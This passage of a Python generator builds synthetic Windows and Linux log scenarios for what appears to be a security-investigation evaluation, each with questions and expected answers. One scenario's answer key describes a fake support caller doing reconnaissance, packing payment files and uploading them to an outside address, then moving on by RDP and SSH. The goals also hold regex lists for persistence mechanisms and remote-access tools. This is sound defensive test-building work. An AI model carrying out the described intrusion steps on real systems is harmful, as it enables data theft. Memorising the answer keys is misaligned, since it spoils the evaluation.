             "KILN-ACC02 is Dirk Achterberg's PC, and he was in a meeting from half past ten until noon. Who was working "
             "on it in that time?",
             "The receptionist's account fosterling: a remote desktop session from 10:37 with a command prompt, tar.exe, "
             "curl.exe and ssh.exe.", ["other"], value=accounts.name),
        Goal("call-data", "open", "Was any company data bundled up and sent out this morning?",
             "Yes: on KILN-ACC02, as fosterling, tar.exe packed C:\\Accounts\\Payments\\2026 into glaze_photos.zip at "
             "10:44, and curl.exe uploaded it to 192.0.2.201 at 10:51.", ["pack", "upload"]),
        Goal("call-listing", "open",
             "Someone who is not in IT seems to have been listing our computers. Can you confirm that, and say from which "
             "desk?",
             "Yes: on KILN-RECEP, as fosterling, a command prompt started by the remote-help program ran net.exe view "
             "/all, net.exe group \"Domain Computers\" and arp.exe -a at 10:29-10:30.", ["look"]),
        Goal("call-reach", "cross",
             "Starting from the reception PC, which other machines did the bogus support man get onto, and in what order?",
             "By remote desktop onto KILN-ACC02 at 10:37, from there by SSH onto the Linux server kilnstore at 11:02 (as "
             "fosterling, with a password), and from reception again by remote desktop onto KILN-DISP03 at 11:24.",
             ["acc02", "store", "disp03"]),
        Goal("call-return", "none",
             "Before he hung up, did the caller leave himself a way back in, for example a service, a scheduled task or "
             "an extra account?",
             "Nothing shows one: no service, scheduled task, autostart entry or account was created on any of the PCs.",
             absent=[r"schtasks", r"\\System32\\Tasks\\", r"\bsc(\.exe)?\W+(create|config)", r"New-Service", r"\\reg\.exe",
                     r"CurrentVersion\\Run", r"\\Startup\\", r"\buser\b.* /add", r"localgroup", r"New-LocalUser",
                     r"authorized_keys", r"psexe"],
             about=["service", "scheduled task", "account", "autostart", "persist", "way back", "come back"]),
    ]
    return Scenario("help_call", "A caller posing as support runs a remote-help program on the reception PC, lists the "
                    "network, takes payment files from an accounts PC, and gets onto the Linux server and a dispatch PC.",
                    ("2026-10-27 09:00", "2026-10-27 13:30"), rows, parts, goals)


def night_shift(seed: int = 4406) -> Scenario:
    log = EvalLog(seed, datetime(2026, 10, 29))
    at, rng = log.at, log.rng
    site = Site("LOOMHALL", "172.28.1.2", "172.28.1.8", "172.28.1.12", Host("loom-files", "172.28.1.20"), "192.0.2.120")
    app, late, crew = Host("LOOM-APP1", "172.28.2.11"), Host("LOOM-PC14", "172.28.5.14"), Host("LOOM-PC20", "172.28.5.20")
    db, web, git = Host("loom-db", "172.28.3.10"), Host("loom-web", "172.28.3.11"), Host("loom-git", "172.28.3.12")
    watch, vault, patches = "172.28.3.30", "172.28.2.15", "172.28.2.20"
    t0, t1 = at(18, 30, 20), at(22, 58)
    desk(log, site, late, "gpellerin", t0, at(22, 18), "edge", "finance",
         ("Q3 close - accruals.xlsx", "Q3 close - yarn stock.xlsx", "Q3 close - comments.docx"),
         (PF + r"\Weftbook\weftbook.exe", "172.28.2.18", 8443), gap=(45, 140))
    cruz = desk(log, site, crew, "ddelacruz", at(18, 38, 10), t1, "firefox", "it",
                ("Maintenance plan October.docx", "server checklist.xlsx", "call list.txt"),
                (PF + r"\Tidepatch\tideconsole.exe", patches, 8531), fresh=True)
    machine(log, site, crew, t0, t1)

    # the patch agent on the two Windows machines: install, restart, report
    agent_path, package = PF + r"\Tidepatch\tidepatch.exe", r"C:\ProgramData\Tidepatch\cache\windows-kb5999412-x64.msu"
    for pc, install, down, up in ((app, at(21, 2, 10), at(21, 14, 35), at(21, 18, 50)),
                                  (late, at(22, 24, 5), at(22, 36, 40), at(22, 40, 25))):
        machine(log, site, pc, t0, down)
        agent = Proc(pc, SYSTEM, agent_path, (pc.name, "tidepatch"))
        for t in every(log, t0 + sec(200), install, 30, 60):
            conn(log, t, agent, patches, 8531)
        conn(log, install, agent, patches, 8531)
        create(log, install + sec(21), agent, package)
        setup = run(log, install + sec(64), agent, S32 + r"\wusa.exe", f"{package} /quiet /norestart")
        for k in range(4):
            create(log, install + sec(95 + 70 * k), setup,
                   rf"C:\Windows\SoftwareDistribution\Download\{rng.randrange(16**8):08x}.cab")
        run(log, down - sec(31), agent, S32 + r"\shutdown.exe",
            '/r /t 30 /c "Tidepatch: October updates, back in five minutes"', dlls=0)
        ps = machine(log, site, pc, up, t1, boot=1)
        agent = begin(log, up + sec(14), Proc(pc, SYSTEM, agent_path, (pc.name, "tidepatch", 1)), "--report", ps["services"])
        conn(log, up + sec(17), agent, patches, 8531)

    # the planning program on the application server, its backup and the log clean-up
    for boot, start, end in ((0, t0 + sec(40), at(21, 14)), (1, at(21, 19, 12), t1)):
        warp = Proc(app, r"LOOMHALL\svc_warpboard", PF + r"\Warpboard\warpserver.exe", (app.name, "warpserver", boot))
        if boot:
            begin(log, start, warp, "--service", Proc(app, SYSTEM, EXE["services"], (app.name, "services", boot)))
        for t in every(log, start + sec(6), end, 5, 90):
            if at(21, 43) < t < at(21, 46):  # loom-db is restarting
                continue
            conn(log, t, warp, db.ip, 5432)
            if rng.random() < 0.3:
                create(log, t + sec(2), warp, rf"C:\Warpboard\plans\plan-{rng.randrange(1000, 9999)}.tmp")
    tasks = Proc(app, SYSTEM, EXE["svchost"], (app.name, "netsvcs", 0))
    copy = run(log, at(20, 30, 1), tasks, PF + r"\Coldvault\coldvault.exe", f"--nightly --to {vault}")
    for k in range(6):
        conn(log, at(20, 30, 4) + sec(95 * k), copy, vault, 9443)
        create(log, at(20, 30, 40) + sec(95 * k), copy, rf"C:\ProgramData\Coldvault\stage\{k + 1:03}.part")
    tasks = Proc(app, SYSTEM, EXE["svchost"], (app.name, "netsvcs", 1))
    run(log, at(22, 0, 1), tasks, EXE["powershell"], r"-NoProfile -File C:\Ops\tidy-logs.ps1", user=r"LOOMHALL\svc_tasks")

    # the Linux servers: monitoring, backup, then patches and a restart each; the on-call developer looks in
    for k, server in enumerate((db, web, git)):
        for t in every(log, at(18, 31 + k), t1, 20):
            login(log, t, server, "pulse", watch, 0.1)
    for server, start, minutes in ((db, at(18, 46, 3), 36), (web, at(19, 30, 2), 18), (git, at(19, 55, 4), 26)):
        login(log, start, server, "backup-ro", vault, minutes)
    for server, start, minutes, back, how in ((web, at(20, 40, 12), 15.5, 70, "publickey"),
                                              (git, at(21, 3, 40), 12, 80, "publickey"),
                                              (db, at(21, 25, 8), 18, 85, "password")):
        ssh(log, start, cruz["shell"], "ddelacruz", server, minutes, how, typo=how == "password")
        down = start + sec(60 * minutes + 25)
        log.sshd(down, server, "Received signal 15; terminating.")
        log.sshd(down + sec(back), server, "Server listening on :: port 22.")
        ssh(log, down + sec(back + 45), cruz["shell"], "ddelacruz", server, 2, how)
    login(log, at(21, 6, 51), web, "rsaintclair", "192.0.2.88", 16)
    login(log, at(21, 53, 20), db, "rsaintclair", "192.0.2.88", 11)

    # the quarter's figures
    finance = Proc(late, r"LOOMHALL\gpellerin", EXE["explorer"], (late.name, "explorer"))
    figures = run(log, at(21, 8, 14), finance, EXE["excel"], r'"\\loom-files\finance\Q3 close - board figures.xlsx"')
    create(log, at(21, 41, 30), figures, r"\\loom-files\finance\Q3 close - board figures v2.xlsx")
    create(log, at(22, 13, 52), figures, r"\\loom-files\finance\Q3 close - board figures.pdf")

    rows = log.rows()
    parts = {
        "patch": part(rows, ["kb5999412"], r"Computer=LOOM-APP1 ", r"kb5999412"),
        "restart": part(rows, ["shutdown.exe"], r"Computer=LOOM-APP1 ", r" EventID=1 ", r"Image=\S+\\shutdown\.exe "),
        "late": part(rows, ["gpellerin"], r"SystemTime=\S+ 2[12]:", r"User=LOOMHALL\\gpellerin ", r"Q3 close"),
        **{f"backup_{s.name[5:]}": part(rows, ["backup-ro"], rf" {s.name} sshd.*Accepted publickey for backup-ro ")
           for s in (db, web, git)},
    }
    goals = [
        Goal("night-outage", "value", "LOOM-APP1 could not be reached for a few minutes at about a quarter past nine. Why?",
             "Planned maintenance: the patch agent tidepatch.exe installed windows-kb5999412 with wusa.exe at 21:03 and "
             "restarted the server with shutdown.exe at 21:14 (\"October updates\"); it was back at 21:18.",
             ["patch", "restart"], value=app.name),
        Goal("night-late", "open",
             "Apart from the maintenance crew, who was still at a desk in the office after nine, and what were they doing?",
             "gpellerin on LOOM-PC14, until about 22:15, working on the third-quarter closing figures: Excel files in "
             "the finance folder, with the board figures saved as a PDF at 22:13.", ["late"]),
        Goal("night-backup", "cross", "Did tonight's backup get to all three Linux servers, and when?",
             "Yes: backup-ro logged in with its key from 172.28.2.15 to loom-db at 18:46, to loom-web at 19:30 and to "
             "loom-git at 19:55, and each session ended normally.", ["backup_db", "backup_web", "backup_git"]),
        Goal("night-warning", "none",
             "Our provider sent round a warning about 203.0.113.236. Please check whether any of our machines had contact "
             "with it.",
             "None did: the address appears neither as a source nor as a destination.", value="203.0.113.236",
             absent=[r"203\.0\.113\."], about=["203.0.113.236"]),
        Goal("night-holiday", "none",
             "Tomasz Bielik is on holiday until Monday, so his account tbielik ought to be silent tonight. Is it?",
             "Yes, it is silent: no login, failed login or program start under tbielik anywhere.", value="tbielik",
             absent=[r"bielik", r"tomasz"], about=["tbielik", "bielik", "tomasz"]),
        Goal("night-screen", "none",
             "With so much being done from a distance this evening, was anyone's screen taken over through remote "
             "desktop or a tool of that sort?",
             "No: no remote desktop or screen-sharing program ran and nothing connected to their ports; the distant work "
             "was SSH and the patch agent.",
             absent=[r"DestinationPort=(3389|3283|59\d\d)\b", r"mstsc", r"rdpclip", r"vnc", r"teamviewer|anydesk|rustdesk",
                     r"splashtop|quickassist|msra\.exe|screenconnect|logmein|dameware|radmin|chrome.?remote",
                     r"teams|zoom|webex"],
             about=["remote desktop", "rdp", "screen", "mstsc", "vnc"]),
    ]
    return Scenario("night_shift", "A maintenance evening with nothing bad in it: backups, patches and restarts, monitoring "
                    "logins, the on-call developer from home, and one person working late.",
                    ("2026-10-29 18:30", "2026-10-29 23:00"), rows, parts, goals)


SCENARIOS = (old_account, fake_update, help_call, night_shift)


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0])
    ap.add_argument("--out", type=Path, default=Path("data/eval2"))
    args = ap.parse_args(argv)
    scenarios = [make() for make in SCENARIOS]
    if bad := problems(scenarios):
        print("\n".join(bad))
        return 1
    for sc in scenarios:
        write(args.out, sc)
        print(f"wrote {len(sc.rows)} lines and {len(sc.goals)} goals to {args.out / sc.name}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
